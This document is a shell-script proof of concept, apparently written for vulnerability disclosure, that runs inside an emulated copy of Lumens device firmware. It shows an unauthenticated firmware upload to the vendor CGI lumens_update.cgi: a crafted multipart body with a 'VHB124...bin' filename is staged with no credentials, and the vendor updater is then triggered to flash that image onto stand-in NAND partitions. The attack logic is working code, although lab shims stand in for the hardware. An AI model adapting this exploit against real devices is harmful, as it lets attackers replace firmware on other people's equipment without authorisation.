#!/bin/sh
# guest_poc.sh - runs as root INSIDE the full-system VM (vendor userland on the Debian
# armmp kernel), started by the initramfs boot script next to the vendor /sbin/init.
#
# Stage 1 is the vendor upload CGI itself (/var/www/fw_upgrade/lumens_update.cgi), run
# the way the vendor boa runs it for "POST /fw_upgrade/lumens_update.cgi": boa spools the
# request body to <tmp>/boa-temp.XXXXXX, exports TMP_FILE_NAME=<that file>, hands it to
# the CGI on stdin; the CGI only looks for filename="..." in the first bytes, requires
# "VHB124" and ".bin" in that name and renames the spooled file to /tmp/fwBin/<name>.
# No credential of any kind is involved. boa itself needs the TI CMEM driver and does
# not start in this VM, so the spool file is written by the PoC script instead.
# Stage 2 starts the vendor updater /opt/lumens/upgrade exactly as lumensCms does
# (SysV message type 25, cmd 0x32c, arg 0x200 = scan /tmp/fwBin) via /lab/launch and
# lets it verify the staged file and run its flash routine on stand-in /dev/mtdN
# (plain files; kernel MTD ioctls answered by mtdshim.c through LD_PRELOAD).
# doUpgrade() first asks the vendor "state machine" service (queue 0x441113) to change
# the system state and blocks until it answers; in the VM that service never answers
# (it waits for the missing TI hardware), so /lab/svcstandin answers in its place.
#
# usage in guest: guest_poc.sh <case>=<image>[:<max-seconds>] [<case>=<image>[:<max-seconds>] ...]
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
exec </dev/console >/dev/console 2>&1
sleep "${POC_WAIT:-55}"

echo '=== PoC: guest state ==='
echo "kernel: $(uname -r)   /proc/cmdline: $(cat /proc/cmdline | cut -c1-150)"
echo "init: $(readlink /proc/1/exe)   runlevel: $(/sbin/runlevel 2>&1)"
echo '--- vendor processes (ps):'
ps 2>/dev/null | grep -vE 'ps$|grep|\]' | cut -c1-110 | head -14
echo '--- SysV message queue 0x530304 (key 5440260) and shared memory of the vendor daemons (/proc/sysvipc):'
cat /proc/sysvipc/msg | grep -E 'key|5440260' | cut -c1-80
cat /proc/sysvipc/shm | grep -E 'key|1245728|12930021' | cut -c1-70

sz() { wc -c < "$1" 2>/dev/null | tr -d ' '; }
exp() { awk -v p="$1" '$1==p {print $2}' "$2"; }
B='----PoCBoundary1234'

table() {
    # every stand-in partition is compared byte for byte with that section of the staged image
    # (sections were extracted on the host into /lab/sec_<case>_mtd<N>.bin)
    echo "--- stand-in NAND partitions after the run (byte comparison with the sections of the staged image):"
    for n in 0 1 2 3 4 5; do
        s="$(sz "/dev/mtd$n")"
        case $n in 0) l=98304;; 1) l=153600;; 2) l=0;; 3) l=2455552;; 4|5) l=23461888;; esac
        if [ "$s" = 0 ]; then printf '%-11s %10s bytes   untouched\n' "/dev/mtd$n" "$s"; continue; fi
        sec="/lab/sec_$1_mtd$n.bin"; [ "$n" = 4 ] && sec="/lab/sec_$1_mtd5.bin"   # both rootfs slots hold the same section
        if [ -f "$sec" ] && head -c "$l" "/dev/mtd$n" | cmp - "$sec" >/dev/null 2>&1; then
            r="IDENTICAL to image section ($(sz "$sec") bytes)"
        else
            r="DIFFERENT from image section"
        fi
        if [ "$l" -gt 0 ] && [ "$l" -le 2455552 ]; then m="md5(first $l) $(head -c "$l" "/dev/mtd$n" | md5sum | cut -c1-32)"; else m=""; fi
        printf '%-11s %10s bytes   %s %s\n' "/dev/mtd$n" "$s" "$m" "$r"
    done
    echo "--- md5 of the image sections (computed on the host):  $(tr '\n' ' ' < /lab/expected_$1.txt | cut -c1-200)"
    echo "--- /dev/mtd8 (boot-slot flag partition): $(sz /dev/mtd8) bytes"
    hexdump -C /dev/mtd8 2>/dev/null | head -3
}

watch() {
    # one status line every 10 s while the updater runs: scheduler state, kernel wait channel,
    # syscall it is in, and how many bytes exist in the stand-in partitions
    k=0
    while kill -0 "$1" 2>/dev/null; do
        sleep 10
        k=$((k + 1))
        kill -0 "$1" 2>/dev/null || break
        echo "    [updater +$((k * 10))s] state=$(cut -d' ' -f3 /proc/$1/stat 2>/dev/null) wchan=$(cat /proc/$1/wchan 2>/dev/null) syscall#=$(cut -d' ' -f1 /proc/$1/syscall 2>/dev/null)  bytes: mtd0=$(sz /dev/mtd0) mtd1=$(sz /dev/mtd1) mtd3=$(sz /dev/mtd3) mtd4=$(sz /dev/mtd4) mtd5=$(sz /dev/mtd5) mtd8=$(sz /dev/mtd8)"
        if [ "$k" = 1 ]; then echo "        --- updater stderr so far: $(head -c 300 "$2" 2>/dev/null | tr '\n' '|' | cut -c1-260)"; fi
        if [ "$k" = 1 ] || [ "$k" = 3 ]; then
            for t in /proc/$1/task/*; do
                echo "        $(basename $t): wchan=$(cat $t/wchan 2>/dev/null) syscall=<nr arg0 arg1 arg2 arg3 arg4 arg5 sp pc>: $(cut -d' ' -f1-8 $t/syscall 2>/dev/null)"
            done
        fi
    done
}

run_case() {
    spec="${1%%:*}"; wait_s="${1#*:}"; [ "$wait_s" = "$1" ] && wait_s="${POC_UPDATER_WAIT:-100}"
    name="${spec%%=*}"; img="${spec#*=}"; base="$(basename "$img")"
    echo
    echo "=== PoC case $name: image $img ($(sz "$img") bytes; sha256 see /lab/sha256_$name.txt) ==="
    rm -f /tmp/fwBin/* 2>/dev/null
    for n in 0 1 2 3 4 5 8; do : > "/dev/mtd$n"; done
    spool=/tmp/fwBin/boa-temp.poc123
    {
        printf '%s\r\n' "--$B"
        printf '%s\r\n' "Content-Disposition: form-data; name=\"files[]\"; filename=\"$base\""
        printf '%s\r\n' 'Content-Type: application/octet-stream'
        printf '%s\r\n' ''
        cat "$img"
        printf '%s\r\n' "--$B--"
    } > /tmp/body.bin
    cp /tmp/body.bin "$spool"
    echo "--- stage 1: the request body boa would spool for POST /fw_upgrade/lumens_update.cgi -> $spool ($(sz "$spool") bytes)"
    echo "    \$ cd /var/www/fw_upgrade && TMP_FILE_NAME=$spool REQUEST_METHOD=POST CONTENT_TYPE='multipart/form-data; boundary=$B' \\"
    echo "       CONTENT_LENGTH=$(sz "$spool") REQUEST_URI=/fw_upgrade/lumens_update.cgi REMOTE_ADDR=192.168.1.100 ./lumens_update.cgi < $spool"
    echo "    (no HTTP_AUTHORIZATION, no HTTP_COOKIE, no REMOTE_USER in the environment)"
    cd /var/www/fw_upgrade || exit 1
    TMP_FILE_NAME="$spool" REQUEST_METHOD=POST CONTENT_TYPE="multipart/form-data; boundary=$B" CONTENT_LENGTH="$(sz "$spool")" \
    REQUEST_URI=/fw_upgrade/lumens_update.cgi REMOTE_ADDR=192.168.1.100 SERVER_PROTOCOL=HTTP/1.1 \
        ./lumens_update.cgi < "$spool"
    echo "(lumens_update.cgi exit status $?)"
    echo '--- /tmp/fwBin after the CGI (what the vendor updater scans):'
    ls -l /tmp/fwBin/ 2>&1 | tail -n +2 | cut -c1-120
    if cmp -s /tmp/fwBin/"$base" /tmp/body.bin; then
        echo "cmp: /tmp/fwBin/$base is byte-identical to the $(sz /tmp/body.bin)-byte request body (the whole multipart body is staged)"
    fi

    echo "--- stage 2: unmodified vendor updater /opt/lumens/upgrade, started the way lumensCms starts it:"
    echo "    \$ LD_PRELOAD=/lab/mtdshim.so /lab/launch 530304 25 32c 200 /opt/lumens/upgrade    # msgsnd {type 25, cmd 0x32c, arg 0x200 = /tmp/fwBin}"
    cd /tmp || exit 1
    t0=$(cut -d. -f1 /proc/uptime)
    err="/tmp/up_$name.err"
    LD_PRELOAD=/lab/mtdshim.so /lab/launch 530304 25 32c 200 /opt/lumens/upgrade 2>"$err" &
    pid=$!
    if [ "${POC_STOP_CONSUMERS:-0}" = 1 ]; then
        echo "    (the vendor \"state machine\" service never answers in the VM: 3 s after the updater started, the stand-in queues the replies it waits for)"
        sleep 3
        /lab/svcstandin reply 2>&1
    fi
    watch "$pid" "$err" &
    wpid=$!
    i=0; full=0
    while [ "$i" -lt "$wait_s" ]; do
        sleep 2; i=$((i + 2))
        if [ "$(sz /dev/mtd0)" -ge 98304 ] && [ "$(sz /dev/mtd1)" -ge 153600 ] && [ "$(sz /dev/mtd3)" -ge 2455552 ] \
           && { [ "$(sz /dev/mtd4)" -ge 23461888 ] || [ "$(sz /dev/mtd5)" -ge 23461888 ]; }; then
            full=1
            break
        fi
        # the updater reports errors on stderr (unbuffered): stop as soon as it has ruled on the image
        if grep -q 'Chceksum Error\|FW File not found\|mesg get fail\|upgrade done' "$err" 2>/dev/null; then
            sleep 5
            break
        fi
    done
    [ "$full" = 1 ] && sleep 5
    kill "$pid" 2>/dev/null; sleep 1; kill -9 "$pid" 2>/dev/null
    wait "$pid" 2>/dev/null
    echo "--- updater stderr (unbuffered) and stdout (console, line-buffered) so far:"
    cat "$err" 2>/dev/null | cut -c1-200
    echo "--- PoC script stopped the updater ${i}s after its start (exit status $? = SIGTERM from the PoC script)"
    table "$name"
    echo "--- first 96 bytes written to /dev/mtd3 (kernel uImage header; bytes 0x20-0x3f are the image name):"
    hexdump -C /dev/mtd3 2>/dev/null | head -6
    echo "=== PoC case $name end ==="
}

if [ "${POC_STOP_CONSUMERS:-0}" = 1 ]; then
    echo '--- lab adaptation: the vendor daemons behind queue 0x441113 (state machine) take the updater request but never answer in the VM;'
    echo '    they are suspended (SIGSTOP) before the stand-in queues its replies, otherwise they would take those as well:'
    for d in /proc/[0-9]*; do
        case "$(readlink "$d/exe" 2>/dev/null)" in
            */swwdt|*/lumensCore|*/system_server) kill -STOP "${d#/proc/}" && echo "    kill -STOP ${d#/proc/}   ($(readlink "$d/exe"))" ;;
        esac
    done
fi
echo '--- lab stand-in for the vendor "state machine" service (message queue key 0x441113, see svcstandin.c):'
/lab/svcstandin 2>&1 &
sleep 2

for c in "$@"; do run_case "$c"; done
echo '=== PoC done ==='
